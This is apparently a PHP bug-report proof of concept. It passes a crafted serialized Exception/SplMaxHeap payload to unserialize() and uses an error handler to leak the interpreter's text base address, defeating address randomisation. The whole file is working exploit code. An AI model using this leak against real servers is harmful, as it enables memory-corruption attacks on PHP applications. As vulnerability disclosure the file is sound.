// source: corpus/issues/22257.md
<?php
$idx = 0;
set_error_handler(function($code, $msg) use (&$idx) {
    if (!preg_match('/frame (\d+)/', $msg, $m)) return true;
    if ($idx++ !== 3) return true;
    $addr = (int)$m[1];
    $base = $addr - 0x222eb88;
    printf("text_base = 0x%x\n", $base);
    printf("uninitialized_bucket = 0x%x (text_base + 0x222eb88)\n", $addr);
    return true;
});

$n = "\x00";
unserialize(
    'O:9:"Exception":1:{' .
    's:16:"' . $n . 'Exception' . $n . 'trace";' .
    'O:8:"stdClass":2:{' .
    's:1:"0";' .
    'O:10:"SplMaxHeap":2:{' .
    'i:0;a:0:{}' .
    'i:1;a:2:{' .
    's:5:"flags";i:0;' .
    's:13:"heap_elements";a:2:{i:0;s:0:"";i:1;R:1;}' .
    '}' .
    '}' .
    'z' .
    '}}'
);
?>
